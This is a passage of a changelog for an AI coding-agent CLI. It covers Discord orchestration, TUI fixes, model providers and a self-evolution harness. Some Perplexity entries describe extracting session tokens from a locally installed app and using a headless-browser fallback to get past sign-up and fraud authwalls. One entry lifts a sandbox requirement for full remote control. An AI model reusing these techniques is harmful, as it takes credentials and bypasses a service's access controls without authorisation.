- **Bilingual Skill Router & Conversational Abstention (`src/agent/skill-router.ts`, `test/karpathy-skill-router.test.ts`):** Add Stage-0 conversational abstention, Korean/English boundary-aware lexical + IDF scoring, single-character Korean tech token (`웹`/`앱`/`깃`/`봇`/`맵`/`뷰`/`툴`) and compound-stem (`딥리서치하고`, `깃푸시`, `실동작검증`) expansions, negated-phrase filtering, optional `routing-index.v1.json` enrichment, and raise `SKILL_ROUTE_TOP_K` from `3` to `8`.

### Fixed
- **Harness² Workspace Component Mapping (`.harness2/workspace.json`):** Map `c5_subagents` (`src/prompts/agents`, `src/agent/subagents.ts`) and `c8_plugins_hooks` (`src/agent/hooks.ts`) to real tracked repository paths so `test/harness2-evolution.test.ts` passes cleanly in fresh CI checkouts as well as locally.
- **Monitor Registry Incomplete-Lease Invariant (`src/agent/monitor-registry.ts`):** Keep unconfirmed/incomplete monitor entries sticky in `active` / `unobserved()` until reaped cleanly, restoring `JobRegistry` parity and `test/shell-lease.test.ts` / `test/monitor-drain.test.ts` guarantees.
- **Post-Abort PTY Stdin Handoff & Coalesced Ctrl+C/Paste-End (`src/commands/launch.ts`):** Keep the in-flight abort harness attached across turn teardown until `interactiveTurnActive` clears (preserving post-abort partial input), process coalesced `\u0003`/`PASTE_END`/command segments in `captureAfterAbort`, and handle leading Ctrl+C before trailing commands in `kfDataHandler` without falsely exiting.

## [1.0.13] - 2026-11-23
_Discord orchestrator emoji lifecycle reactions, live in-place Thinking status cards, and live-verified Orca/tilde/launchd fixes._

### Added
- **Discord Reaction Lifecycle & Live Thinking Status (`src/orch/engine.ts`, `src/orch/discord-api.ts`, `src/orch/orca.ts`, `src/orch/types.ts`):** Acknowledge queued messages and cycle transitions via Discord emoji reactions (`👀` queued → `🧠` thinking/dispatched → `🔍` verifying → `✅`/`🔄`/`❌`/`🛑` outcomes, plus `!orch` command reactions), emit periodic Discord `typing` indicators while workers are active, extract live `thinking`/`planning`/`executing`/`reporting` phases from ANSI-colored Orca `jeo` screens, and update a single editable live status card in-place (`PATCH` + silent `DISCORD_SILENT_FLAGS`) with dedup and transient-error protection.

### Fixed
- **Orca CLI Worker Spawn & Screen Classification (`src/orch/orca.ts`):** Pass `--worktree path:<absPath>` and `--title` (replacing invalid `--worktree-path`), parse nested `result.terminal.handle` and object-shaped `{ code, message }` errors, strip ANSI sequences before matching, and prioritize explicit bottom `◆ hud ... ● done` footers over older scrollback output.
- **Tilde (`~`) Path Expansion & Linked Config Ergonomics (`src/orch/store.ts`, `src/orch/daemon.ts`, `src/orch/launchd.ts`, `src/commands/orch.ts`):** Expand `~` consistently across `tokenFile`, `repoPath`, `orcaWorktreePath`, `orcaBin`, `configFiles`, `orchHome`, CLI `assign`, and macOS `launchd` plists; report linked `.jeo/orch.json` ownership when unassigning linked or shadowed routes; and fix `currentJeoCommand()` for compiled `./dist/jeo` and `/$bunfs/` binaries.
- **Orchestrator State & Safety Guards (`src/orch/engine.ts`, `src/orch/daemon.ts`, `src/commands/orch.ts`, `src/commands/launch/orch-slash.ts`):** Auto-stop deleted Discord threads (HTTP 404 / code `10003`) with `thread_deleted` ledger entries, prevent mid-turn messages from hijacking active reactions or overwriting pending risk gates, enforce per-thread scope on `!orch approve`/`!orch deny`, acquire instance lock in `runOrchOnce`, support live `orcaBin` reload/reset, and reject unknown `daemon` subcommands in CLI and `/orch` without blocking the TUI.

## [1.0.12] - 2026-11-23
_Multi-project Discord Thread Orchestrator & Recursive Orca Loop (`jeo orch` / `/orch`) with repo-local `.jeo/orch.json` live configs and fully configurable routes, gates, and worker pools._

### Added
- **Multi-Project Discord Thread Orchestrator (`src/orch/*`, `src/commands/orch.ts`, `src/commands/launch/orch-slash.ts`, `test/orch/*`):** Route active Discord threads across multiple repositories to IDLE `jeo` workers inside Orca terminals without interrupting BUSY workers; supports debounce coalescing, recursive verification gates with same-failure circuit breaking (`PAUSED_NEEDS_HUMAN`), live mid-run human feedback capture, risky-operation approval gates (`!orch approve` / `!orch deny`) with owner DM alerts, and macOS `launchd` daemon management (`jeo orch daemon install|uninstall|status`).
- **Repo-Local Hidden Configs & Full Configurability (`src/orch/store.ts`, `src/orch/types.ts`, `src/commands/orch.ts`):** Support linking gitignored per-repo `.jeo/orch.json` (`0600`) files (`jeo orch link` / `unlink` / `init --local` / `assign --local`) and `JEO_ORCH_CONFIG` env overlays with live reload on every tick, relative path resolution, and configurable guild, owner, DM channel, token, verification gates, and Orca binary (`--orca-bin` / `JEO_ORCA_BIN`).
- **Interactive `/orch` Slash Command & Architecture Diagram (`src/tui/components/slash.ts`, `src/tui/components/autocomplete.ts`, `assets/orch-flow.png`, `README*.md`):** Register `/orch` in REPL slash commands and Tab autocomplete with workspace `cwd` resolution, and document the orchestrator workflow with an architecture diagram across English, Korean, Japanese, and Chinese READMEs.

## [1.0.11] - 2026-11-22
_Support `max` thinking level with live per-model capability metadata, automatic clamping, and Perplexity-first web search documentation._

### Added
- **5-Level Thinking Ladder & Live Model Capability Metadata (`src/ai/model-catalog.ts`, `src/ai/model-discovery.ts`, `src/ai/model-cache.ts`, `src/ai/providers/*`, `src/agent/config-schema.ts`, `src/commands/launch/*`):** Add `max` to `THINK_LEVELS` (`low`..`max`), extract/persist per-model supported thinking levels and limits from live provider endpoints and `models.dev`, and auto-clamp unsupported thinking levels per model across `--thinking`, `/model`, subagent roles, and provider wire payloads.

### Changed
- **Web Search Documentation (`src/agent/web-search.ts`):** Align header and `resolveSearchChain` doc comments with runtime precedence (explicit `JEO_SEARCH_PROVIDER` → Perplexity when authenticated → active model's native search → DuckDuckGo).

## [1.0.10] - 2026-11-20
_Inbound HTTP/SSE agent server (`jeo serve`), GoalFlow workflow engine with HITL resumption, 3-tier local model cascade (`llama.cpp`/`ollama`), and Harness² offline evolution._

### Added
- **Inbound Agent Server & GoalFlow API (`src/server/agent-api.ts`, `src/commands/serve.ts`, `src/agent/goalflow/`):** Expose `jeo serve` supporting `POST /v1/chat/completions` (OpenAI streaming SSE chunks and JSON), `POST /v1/workflows/run` (`spec-first` and `coding` modes with 202 Human-In-The-Loop interrupts), `POST /v1/workflows/resume` (approval/modification/rejection resumption from checkpoint), and model discovery (`GET /v1/models`, `GET /health`).
- **GoalFlow 3-Layer Engine & Jev Runtime Guard (`src/agent/goalflow/`):** Implement declarative `StateGraph` with barrier-synchronized fan-in, bounded fan-out (`Send[]`), file-based durable checkpointer, and two-phase middleware pipeline strictly executing control gates (Jev runtime guard) before prompt enhancement.
- **Local Model 3-Tier Tool Cascade (`src/ai/providers/llama-cpp.ts`, `src/ai/providers/local-capabilities.ts`, `src/ai/providers/ollama.ts`):** Auto-probe context length and chat template capabilities on `llama.cpp` and `Ollama`, cascading through native tool calling, structured schema (GBNF / JSON schema), and markdown prose with persistent tier demotion.
- **Harness² Offline Self-Evolution (`src/agent/dev/harness2-offline.ts`, `src/agent/dev/trace-collector.ts`, `src/commands/evolve-core.ts`):** Collect execution traces (parse bounces, tool failures, tier step-downs) and execute offline candidate generation, multi-stage scoring, and atomic rule/skill promotion.

## [1.0.9] - 2026-11-19
_Fix post-submit Ctrl+C exit collapse and background `imagePasteInFlight` check after clearing an open paste._

### Fixed
- **Post-submit Ctrl+C collapse & `imagePasteInFlight` (`src/commands/launch.ts`, `test/discord-live-session.test.ts`):** Reset `lastCtrlCAt` once a prompt submits and exclude background `imagePasteInFlight` scans from `promptHasContent()` so a subsequent Ctrl+C on an empty prompt exits immediately even within 50ms of clearing an earlier paste.

## [1.0.8] - 2026-11-19
_Fix launch paste-state leak and direct-prompt race across remote turn cancellation and Ctrl+C/paste-end cleanup._

### Fixed
- **Launch direct-prompt & paste-abort cleanup (`src/commands/launch.ts`, `test/discord-live-session.test.ts`):** Reset `explicitDraftPaste`/`draftHasPaste`, `promptPasteActive`, `queuedPromptInput` paste state, and prefill/paste-epoch baselines on `queueBusyClear()` and `clearTypedInput()`, clear `emergencyInput.partial`/`emergencyPaste` when Ctrl+C closes an emergency paste in `captureAfterAbort`, guard `handleCtrlCByte` against `PASTE_START` payloads, and exclude background drag-and-drop `imagePasteInFlight` scans from `explicitPastedDraft` so `/discord control off` succeeds reliably after cancelling a turn with an open bracketed paste.

## [1.0.7] - 2026-11-19
_TUI render/throttling optimization, `jeo-mem` incremental edges & watcher sync, MCP Buffer framing, skill catalog caching, and CLI cold-start / `--tmux` batching._

### Changed
- **TUI rendering & timer hygiene (`src/tui/app.ts`, `src/tui/renderer.ts`, `src/tui/components/{width,forge,status,color}.ts`):** Deduplicate `truncateToWidth` in production `draw()`/`Renderer.render()`, gate sync-escape output on a `dirty` flag, add fast-path width checks, split `(elapsed)` suffixes from gradient memo keys, render `dim: true` forge boxes directly, bound macOS `defaults read` with a 250ms timeout, add `start()` re-entrancy guards + `timer.unref()`, detach `drain` / reset turn state in `finish()`, and defer `onToolProgress` sanitization until draw.
- **Agent tools, fan-out & skill catalog (`src/agent/tools.ts`, `src/agent/task-tool.ts`, `src/skills/catalog.ts`):** Cap `readTool` / `summarizeTypeScriptStructure` AST parsing at 512 KiB, preload `memoryPromptSection` once per `createTaskTool` fan-out batch, deduplicate `skillDirs` roots, add 2s TTL + stat-validated `loadSkills` caching, and reuse a singleton `dlopen` handle in `readAuthorizedSkillFile`.
- **`jeo-mem` incremental graph & MCP framing (`packages/jeo-mem/src/{edges,mcp}.ts`, `src/mcp/server.ts`):** Replace full `code_edges` rebuilds with transactional incremental per-file updates, raise `jeo-mem` MCP sync TTL to 15s with `fs.watch` dirty tracking, and switch `src/mcp/server.ts` to $O(N)$ `Buffer`-based framing with 16 MiB frame / 16 KiB header limits and pipelined post-error draining.
- **CLI cold start & `--tmux` batching (`src/commands/launch.ts`, `src/commands/launch/tmux.ts`):** Handle `--help`/`--list`/`--tmux` outer wrapper before loading heavy session modules, convert session-only imports to lazy `import()`, add async `gitDirtyCountAsync` with timeout, and batch `tmux` profile/reap commands via `applyTmuxCommands`.

## [1.0.6] - 2026-11-19
_Fix Linux corrupt SQLite sidecar preservation in `jeo-mem`, `bisectTool` PID watch race, and launch TUI/paste-state cleanup across remote cancellation._

### Fixed
- **`jeo-mem` corrupt DB sidecar backup (`packages/jeo-mem/src/db.ts`):** Detect invalid SQLite file headers in `openDb` and move the corrupt database plus `-wal`/`-shm` sidecars via `backupCorruptDb()` before SQLite opens the path with `PRAGMA journal_mode=WAL` (preventing Linux WAL teardown from unlinking sidecars first).
- **Launch TUI & compact-paste abort cleanup (`src/commands/launch.ts`):** Track `tuiStarted`/`tuiFinished` across `runTurnScoped` so remote-cancelled turns always finish `LaunchTui`, propagate `compactFilter.inPaste` across busy-queue paste checks/clearing, and reset `emergencyPaste` when `PASTE_END` closes an empty draft.
- **Process-session bisect watch test (`test/phase1a-process-session.test.ts`):** Poll alongside `fs.watch` and clear the interval cleanly in `finally` to avoid Linux `inotify` rename races.

## [1.0.5] - 2026-11-19
_In-place TTY subagent HUD panel without scrollback push, multi-language `jeox`/`jeo-mem` extended code-graph indexing, and runtime hardening across auth locks, compaction, browser/debug sessions, Perplexity search, OpenAI fallback, Discord, and MCP._
### Added
- **In-place live subagent HUD panel (`src/tui/app.ts`, `src/tui/components/status.ts`, `test/subagent-live-activity.test.ts`, `test/tui-app.test.ts`, `test/tui-activity-regression.test.ts`):** Update the bottom live subagent panel in-place on a TTY across `start`/`step`/`tool`/`thinking` events without pushing scrollback lines mid-turn, preserve stable worker ordering (`index`/`seq`) and constant 2-line row height (≤3 workers), surface tool summaries and total tool counts, show `(sub ×N)` in the status line, and commit a single summary card on `done`/`error`.
- **Extended multi-language `jeo-mem` / `jeox` code-graph index (`packages/jeo-mem/src/{extract-ext,indexer-ext,query-multi,cli,db,index}.ts`, `src/agent/jeox-tool.ts`, `packages/jeo-mem/test/ext.test.ts`):** Index C/C++, C#, Go, Java, and Shell definitions, imports/includes, and calls into `jeo-ext.db` alongside `jeo.db`, and aggregate `where-defined`, `who-calls`, `what-calls`, `impact`, `search`, and `stats` across both databases.

### Fixed
- **Runtime, auth, compaction & channel hardening:** Clean up compaction native tool-call/result elision (`src/agent/compaction.ts`), serialize browser launch/close (`src/agent/browser-session.ts`) and CDP session lifecycle (`src/agent/debug-session.ts`), harden OAuth lock nonces and Perplexity session verification/fallback (`src/auth/{storage,callback-server,shared-pool-bridge,flows/perplexity}.ts`, `src/agent/web-search.ts`), guard OpenAI Responses fallback (`src/ai/providers/openai.ts`), improve retry/watchdog timer cleanup (`src/ai/model-manager.ts`, `src/util/retry.ts`), and harden launch input/paste, signal propagation, Discord/messenger recovery, Telegram daemon control, and MCP tool handling.

## [1.0.4] - 2026-11-18
_Harden Discord session allowlist/guardrail enforcement across gateway, live bridge, and daemon control; eliminate false 50k snapshot cap rejections on large repos and markerless directories._

### Fixed
- **Discord session guardrails (`src/messenger/discord.ts`, `src/messenger/gateway.ts`, `src/messenger/live-session.ts`, `src/agent/notify/discord-daemon.ts`, `src/commands/launch.ts`):** Reject non-allowlisted users before REST channel/thread lookups, require recovered `Request <id>` thread originators to remain in `allowedUserIds`, reject DM+guild mismatches and `\u0003`/slash/bang/dollar remote command injection in `/discord live`, enforce live on-disk `allowedUserIds` checks in `launch.ts` (`onSandboxControl`, `onRemoteRequest`, `onUserMessage`), inject host-provided `trustedContext` guardrails on remote Discord turns, and redact bot tokens from outbound Discord replies.
- **Workspace snapshot & verification gate (`src/agent/workspace-snapshot.ts`, `src/agent/snapshot-target.ts`, `src/agent/engine.ts`, `src/agent/loop-guards.ts`):** Expand `WORKSPACE_SNAPSHOT_EXCLUDED_DIRS` (Python/Rust/JS/mobile/Unity caches), add `snapshotGitWorkspace` fallback when FS walks hit the 50k entry cap, fail open for markerless capped container directories while still bracketing nested projects, and recognize multiline/additional language verifiers (`swift`, `flutter`/`dart`, `mix`, `zig`, `ctest`, `pyright`, `biome`, `oxlint`, `turbo`, `dotnet build`).

## [1.0.2] - 2026-11-18
_Fix Perplexity `web_search` live SSE parsing, logged-out macOS token filtering, Korean/upsell authwall detection, and Playwright in-page browser fallback; surface Perplexity across `status`/`doctor`/`provider`/onboarding._

### Fixed
- **Perplexity live search & auth hardening (`src/agent/web-search.ts`, `src/auth/flows/perplexity.ts`, `test/web-search.test.ts`, `test/perplexity-auth.test.ts`):** Ignore logged-out `ai.perplexity.mac` tokens (`cachedLaunchLoginStatus = 0` or empty `/api/auth/session`), avoid stopping SSE streams early on intermediate `status: "PENDING", final: true, final_sse_message: false` chunks, detect `fraud_authwall_upsell` and Korean sign-up walls, and fall back to a cached headless Playwright Chromium in-page `perplexity_ask` fetch before DuckDuckGo.
- **Perplexity provider surfaces (`src/commands/status.ts`, `src/commands/doctor.ts`, `src/commands/provider.ts`, `src/commands/launch.ts`, `src/tui/components/provider-picker.ts`, `test/perplexity-provider-surfaces.test.ts`):** Report search-provider readiness in `jeo status`, `jeo doctor`, and `jeo provider`, and include `perplexity` in onboarding API-key hints.

## [1.0.1] - 2026-11-18
_Fix `jeo evolve-core` isolated git worktree probe dependency resolution by symlinking `node_modules` from the source repo, and release `1.0.1` cleanly to npm._

### Fixed
- **Isolated worktree probe dependency resolution (`src/agent/dev/evolution-bridge.ts`, `test/harness2-evolution.test.ts`):** Symlink `node_modules` from the repository into `/tmp/jeo-evolve-probe-*` worktrees created by `createGitWorktree()` so `bun run typecheck` and test probes resolve workspace dependencies inside isolated probes.

## [1.0.0] - 2026-11-18
_Release jeo-code 1.0.0 with always-on Karpathy prompt discipline + budget caps, Harness² Propose–Probe–Compose self-evolution in `jeo evolve-core`, and aligned spec-first workflow skills._

### Added
- **Harness² Propose–Probe–Compose self-evolution (`src/agent/dev/evolution-bridge.ts`, `src/commands/evolve-core.ts`, `src/cli/runner.ts`, `src/agent/loop-guards.ts`, `test/harness2-evolution.test.ts`):** Add `runProposeProbeComposeEvolution` (task freeze with hidden probe commands → baseline probe → isolated git worktree proposal → candidate probe → regression gate `classifyProbeRegression` → compose or rollback) and persistent `.harness2/library/<domain>.jsonl` records, exposed via `jeo evolve-core [--domain <name>] [--target <path>] [--dry-run]`.
- **Always-on prompt budget & regression guard (`src/agent/engine.ts`, `test/prompt-discipline.test.ts`):** Add `SYSTEM_PROMPT_BUDGET`, `approxPromptTokens`, and `checkDisciplinePromptBudget()` to keep always-on discipline blocks bounded.

### Changed
- **Karpathy discipline & workflow skill alignment (`src/agent/engine.ts`, `src/commands/ralplan.ts`, `src/prompts/skills/{deep-interview,ralplan,team,ultragoal}/SKILL.md`):** Harmonize `OUTPUT_DISCIPLINE` with `KARPATHY_DISCIPLINE` (state assumptions on trivial tasks; stop before coding on non-trivial ambiguity), enforce minimal/non-duplicative component creation and probe steps in `ralplan`, and align bundled workflow skills with Freeze/Probe/Compose and surgical execution.

## [0.12.60] - 2026-11-18
_Align Discord integration with `jeopi` (non-isolated messenger + direct `/discord live` terminal bridge), default Discord setup to connecting a running terminal session, remove `SANDBOX_REQUIRED` from `/discord control`, and surface Perplexity search setup/autocomplete._

### Changed
- **Terminal-first Discord setup & `jeopi`-aligned messenger (`src/messenger/live-session.ts`, `src/messenger/config.ts`, `src/messenger/discord-setup.ts`, `src/messenger/session-pool.ts`, `src/commands/messenger.ts`, `src/commands/launch.ts`, `src/cli/runner.ts`, `src/tui/components/slash.ts`):** Add `jeo discord [setup|check|run|update]` and optional `--config` defaulting to `~/.jeo/discord/messenger.json` (`toolNames: []`, `./workspace`, `./sessions`, no forced sandbox or Git worktree isolation); add `/discord live [<messenger.json>] --allow-full-control`, `/discord stop`, `/discord status`, and `/discord relay` to attach directly to a running terminal session; lift the `SANDBOX_REQUIRED` restriction on `/discord control on --allow-full-control` and `SessionNotifyEndpoint`; remove obsolete `discord-host` / `host-actions` / `thread-registry` / `host-protocol` isolation layers.
- **Perplexity onboarding & autocomplete (`src/ai/provider-status.ts`, `src/commands/setup.ts`, `src/commands/setup-helpers.ts`, `src/tui/components/autocomplete.ts`):** Surface Perplexity as a dedicated search provider in `jeo setup`, `/provider`, `/auth`, `/login`, and `/logout`.


## [0.12.59] - 2026-11-17
_Eliminate `stream idle for 300000ms` stalls with thinking-aware idle windows, automatic effort step-down, and engine recovery; harden Perplexity email OTP cookie forwarding and REPL `/provider login perplexity`._

### Fixed
- **Stream idle timeout & recovery (`src/ai/types.ts`, `src/ai/model-manager.ts`, `src/agent/engine.ts`, `src/util/retry.ts`, `src/util/ops-log.ts`, `test/stream-idle-recovery.test.ts`):** Add `"xhigh"` to `CallOptions.reasoningEffort`, scale `streamIdleMs` (`300s` baseline, `600s` for `high`, `900s` for `xhigh`), reset `idleWatchdog`'s activity baseline per retry attempt (`attemptStartedAt`), step down `reasoningEffort` (`xhigh` → `high` → `medium` → `low`, and `undefined` → `low`) on pre-first-chunk idle retries, and recover both pre-first-chunk and mid-stream `stream idle` errors in `runAgentLoop` instead of aborting the turn.
- **Perplexity email OTP cookie jar & `/provider login perplexity` (`src/auth/flows/perplexity.ts`, `src/commands/launch.ts`, `src/commands/setup.ts`, `test/perplexity-auth.test.ts`):** Forward `Set-Cookie` headers (`next-auth.csrf-token`, Cloudflare cookies) across `/api/auth/csrf` → `/signin-email` → `/signin-otp`, extract `__Secure-next-auth.session-token` from `Set-Cookie` when `verifyData.token` is omitted, include `perplexity` in REPL `/provider login` (`OAUTH_PROVIDERS` and `pickCloudProvider`), and forward prompt labels in `setup.ts` `onManualCodeInput`.

## [0.12.58] - 2026-11-17
_Add cross-platform Perplexity web search (`web_search`) and OAuth/API-key/cookie authentication (`jeo auth login perplexity`, `jeo auth sync`) with parity to `jeopi`._

### Added
- **Perplexity `web_search` provider (`src/agent/web-search.ts`, `test/web-search.test.ts`):** Support `PERPLEXITY_COOKIES`, Perplexity OAuth / macOS `ai.perplexity.mac` app JWT (`__Secure-next-auth.session-token` via `perplexity_ask` SSE with `skip_search_enabled: false` and `always_search_override: true`), direct `PERPLEXITY_API_KEY` / `PPLX_API_KEY` (`api.perplexity.ai/chat/completions`, `sonar-pro`), explicit-only OpenRouter (`perplexity/sonar-pro`) and anonymous fallback, plus automatic failover to DuckDuckGo when unauthenticated `perplexity_ask` returns 0 sources or a sign-up prompt.
- **Cross-platform Perplexity OAuth, config & `jeopi` sync (`src/auth/flows/perplexity.ts`, `src/auth/flows/index.ts`, `src/auth/oauth.ts`, `src/auth/storage.ts`, `src/auth/shared-pool-bridge.ts`, `src/auth/types.ts`, `src/commands/auth.ts`, `src/agent/config-schema.ts`, `src/agent/state.ts`, `test/perplexity-auth.test.ts`):** Register `perplexity` in `OAUTH_PROVIDERS` and `OAUTH_FLOW_REGISTRY` with macOS app token extraction (`darwin` only) and cross-platform Windows/Linux HTTP email OTP login (`perplexity.ai/api/auth`), add `providers.perplexity` and `oauth.perplexity` config/env support, and sync Perplexity OAuth accounts via `jeo auth sync`.

## [0.12.57] - 2026-11-17
_Fix Antigravity Cloud Code Assist Claude/Gemini execution (tool schema `anyOf` flattening, model-scoped cooldowns without Gemini OAuth hijacking, live model catalog/retirements, `MALFORMED_FUNCTION_CALL`/omitted-`finishReason` JSON tool-call salvage), and keep PromptRouter routing OFF by default when assigning tier models._

### Fixed
- **Antigravity Claude tool schemas, thinking & multi-turn replay (`src/agent/tool-schemas.ts`, `src/ai/providers/antigravity.ts`, `src/ai/model-manager.ts`, `src/agent/loop.ts`):** Add `sanitizeAntigravityClaudeToolParameters` to flatten `anyOf` unions (such as `task.parameters.properties.tasks.items`) into JSON Schema draft 2020-12-compliant object/primitive shapes for Cloud Code Assist Claude calls, support `xhigh` thinking budget and `onReasoningStart` propagation, pair `functionCall.id`/`functionResponse.id` for Anthropic `tool_use`/`tool_result`, forward `toolResults` images, avoid cross-model `thoughtSignature` replay, and salvage valid complete JSON tool-call envelopes when Gemini 3.8 Flash emits `MALFORMED_FUNCTION_CALL` or omits `finishReason` with zero native `functionCall` parts while surfacing text snippets on incomplete responses.
- **Antigravity per-model quota isolation & Gemini OAuth fallback (`src/auth/storage.ts`, `src/ai/model-manager.ts`):** Scope Antigravity `rate_limit`/`usage_limit` cooldowns per model instead of poisoning `~/.agents/auth-pool/cooldowns.json` across every Antigravity model on the same account, and restrict `gemini` OAuth fallback to accounts with no dedicated `antigravity` OAuth login so a `429` quota limit never rotates into a `403 PERMISSION_DENIED` masquerading as unauthenticated.
- **Live Antigravity model catalog, retirements & aliases (`src/ai/model-catalog.ts`, `src/ai/model-catalog-compat.ts`, `src/ai/model-retirements.ts`, `src/ai/model-registry.ts`):** Replace retired Antigravity Gemini entries (`gemini-3-flash-agent`, `gemini-3.5-flash-low`, `gemini-3.5-flash-extra-low`, `gemini-pro-agent`, `gemini-3.1-pro-low`) with the live Cloud Code Assist catalog (`gemini-4-hydrogen-*`, `gemini-4-carbon-*`, `gemini-3.8-flash-*`, `gemini-3-flash`), update the recommended default to `antigravity/gemini-4-hydrogen-high`, map retired IDs to live successors, and add `antigravity/opus`/`antigravity/sonnet` aliases.
- **Default PromptRouter route menu OFF (`src/agent/prompt-router.ts`, `src/commands/launch.ts`):** Preserve `config.routing?.enabled ?? false` inside `withRoutingTierSetting` instead of force-enabling routing whenever a `/model` pick assigns a `route <tier>` target.
- **Windows Discord host execution & shell termination fallback (`src/agent/discord-host.ts`, `src/commands/launch.ts`, `src/messenger/thread-registry.ts`):** Allow `workerMode: "host"` on Windows by removing the artificial POSIX restriction in `readDiscordHostBootstrap`, add `killDirect()` fallback in `stopDiscordHostShell` when `shell.killGroup()` returns `unsupported` on Windows, and make worktree/session path comparisons case-tolerant.

## [0.12.56] - 2026-11-17
_Keep Discord and Slack notify daemons connected across long outages and sleep/wake cycles, recover from transient Gateway budget refresh failures, and reset Discord messenger backoff after established sessions._

### Fixed
- **Unbounded Discord & Slack notify daemon reconnects (`src/agent/notify/discord-daemon.ts`, `src/agent/notify/slack-daemon.ts`):** Remove the hardcoded 8-attempt consecutive reconnect ceiling (`maxReconnects` now defaults to `Infinity`, retaining explicit `deps.maxReconnects` override for tests and terminal close-code/auth checks), cap the backoff exponent at 30s without `Infinity` intermediates, and route transient `getGatewayBot()` errors during session-budget refresh through `reconnect()` instead of permanently stopping the daemon (preserving 401 auth denial fast-fail).
- **Discord messenger backoff reset (`src/messenger/discord.ts`):** Reset the gateway reconnect delay back to 5s once `READY` or `RESUMED` establishes a healthy session so subsequent disconnects recover quickly instead of remaining pinned at the 30s backoff ceiling.

## [0.12.55] - 2026-11-17
_Eliminate the circular import between `jeox-tool.ts`, `hooks.ts`, and `engine.ts` so standalone `jeox-tool` imports never hit a TDZ `ReferenceError`._

### Fixed
- **Standalone `jeox-tool.ts` TDZ cycle removal (`src/agent/jeox-tool.ts`, `src/commands/launch.ts`):** Remove the runtime `./hooks` import from `jeox-tool.ts` and pass `sandboxed: Boolean(currentSandboxExecution())` from `launch.ts` into `jeoxScopePromptSection`, making `jeox-tool.ts` a cycle-free leaf module regardless of ESM import order.

## [0.12.54] - 2026-11-17
_Close the `.jeo/db/jeo.db` auto-refresh & `<code_graph_scope>` reference loop across interactive/CLI/MCP/Discord sessions and harden runtime stall, OOM, and PTY `EIO` guards._

### Changed
- **Closed-loop `.jeo/db/jeo.db` auto-refresh & `<code_graph_scope>` reference (`src/agent/jeox-tool.ts`, `src/commands/launch.ts`, `src/commands/launch/flags.ts`, `src/agent/engine.ts`, `src/messenger/host-actions.ts`, `src/tui/components/forge.ts`, `packages/jeo-mem/src/cli.ts`, `packages/jeo-mem/src/mcp.ts`):** Track per-workspace DB freshness (`dirty` hook on workspace mutations + TTL incremental `indexDir` refresh), auto-refresh CLI and MCP `jeox_*` queries, expose `jeox` (`calc`, `bisect`, `jev_decide`) in `launch.ts` `KNOWN_TOOLS`, `buildToolProtocol`, Discord `READ_ONLY_TOOLS`/`AUTO_TOOLS`, and TUI Forge cards, add `jeox`-first symbol/call-graph lookup guidance, and inject compact per-turn `<code_graph_scope>` BM25 location hints into session prompts.

### Fixed
- **Runtime anti-stall, OOM & crash hardening (`src/agent/engine.ts`, `src/agent/tools.ts`, `packages/jeo-mem/src/db.ts`, `packages/jeo-mem/src/indexer.ts`, `packages/jeo-mem/src/query.ts`, `src/util/broken-pipe.ts`, `src/cli.ts`, `src/commands/messenger.ts`, `src/agent/memory.ts`):** Add per-tool watchdog timeouts (`JEO_TOOL_TIMEOUT_MS`) and bounded wrap-up timeouts (`JEO_WRAPUP_TIMEOUT_MS`) in `runAgentLoop`, reject blocking special files (FIFO/socket/device), oversized files (`JEO_MAX_READ_BYTES`), and binary NUL payloads in `readTool`, auto-recover corrupt `.jeo/db/jeo.db` files and fall back to `:memory:` on read-only sandboxes, guard `indexer.ts`/`query.ts` against broken symlinks, vanishing files, and large SQLite `IN` clauses, handle closed-PTY `EIO` write errors cleanly without crash dumps, abort timed-out `memory-distill` `callLlm` sockets, and prevent accidental detached test-runner self-spawning under `bun test`.

## [0.12.53] - 2026-11-17
_Bridge OAuth 429 cooldown pools with jeopi, add local qev:8017 route-model & jev_decide, link @wiki graph edges with qev rerank, and optimize DB/cache memory and latency._

### Added
- **Cross-runtime OAuth pool & 429 cooldown synchronization (`src/auth/shared-pool-bridge.ts`, `src/auth/storage.ts`, `src/commands/auth.ts`):** Share active `anthropic`, `openai`/`openai-codex`, and `antigravity`/`google-antigravity` rate-limit cooldowns via mode-`0600` `~/.agents/auth-pool/cooldowns.json` (with `mtimeNs`-gated in-memory caching and hermetic test isolation) and add `jeo auth sync` to import active OAuth credentials from `~/.jeopi/agent/agent.db`.
- **Local `qev:8017` model router, `jev_decide` tool & subagent quality gate (`src/agent/prompt-router.ts`, `src/agent/jev-tools.ts`, `src/agent/engine.ts`, `src/agent/task-tool.ts`):** Escalate ambiguous heuristic classifications to local `qev:8017` (`/v1/systemone`) with bounded 128-entry LRU caching and a 15s circuit breaker before paid `smol` LLM fallback, expose read-only `jev_decide`, and support optional `JEO_SUBAGENT_EVAL=1` 1-retry evaluation.
- **`llm-wiki` `@wiki/` graph bridge & Noul `rerank` (`packages/jeo-mem/src/indexer.ts`, `packages/jeo-mem/src/query.ts`, `src/agent/jeox-tool.ts`):** Index project-matched `~/vaults/llm-wiki` docs into `@wiki/` chunks and `references` edges surfaced by `whoCalls`, add fail-open 500ms `qev:8017` Noul `rerank` to `search`/`scope`, enable WAL/mmap/cache PRAGMAs, skip `rebuildEdges` on no-op incremental builds, replace `stats().files` with `hasIndexedFiles()`, and cap `dbCache` with LRU eviction (`MAX_DB_CACHE = 4`).

## [0.12.52] - 2026-11-17
_Restore resumed sessions directly onto the interactive working TUI, fix GFM table alignment/wrapping and inline Markdown rendering, and propagate Karpathy discipline across subagent and ralplan roles._

### Changed
- **Interactive working-TUI session restoration (`src/tui/components/transcript.ts`, `src/commands/launch/session-slash.ts`, `src/commands/launch.ts`, `src/commands/launch/slash-views.ts`, `src/cli/runner.ts`):** Add `surface: "tui"` user cards (`renderTuiUserCard`), chronological `formatForgeBox` subagent cards with child Markdown rendering, `extractLastAssistantReply` for `Ctrl+O` detail views after resume, deferred cold-start TTY restoration after `freshWelcomeLines()` with dynamic header session/model sync, interactive `/resume` session switching, and `-r` optional-UUID flag parity.
- **Karpathy discipline propagation (`src/agent/engine.ts`, `src/agent/subagents.ts`, `src/commands/ralplan.ts`, `docs/ecc-jev-routing.md`):** Inject `KARPATHY_DISCIPLINE` across bundled and custom subagent role prompts via `renderRolePrompt`, add `KARPATHY_PLAN_RULES` to `ralplan` `PLANNER`/`ARCHITECT`/`CRITIC` drafting prompts, and refine `OUTPUT_DISCIPLINE` ambiguity guidance.

### Fixed
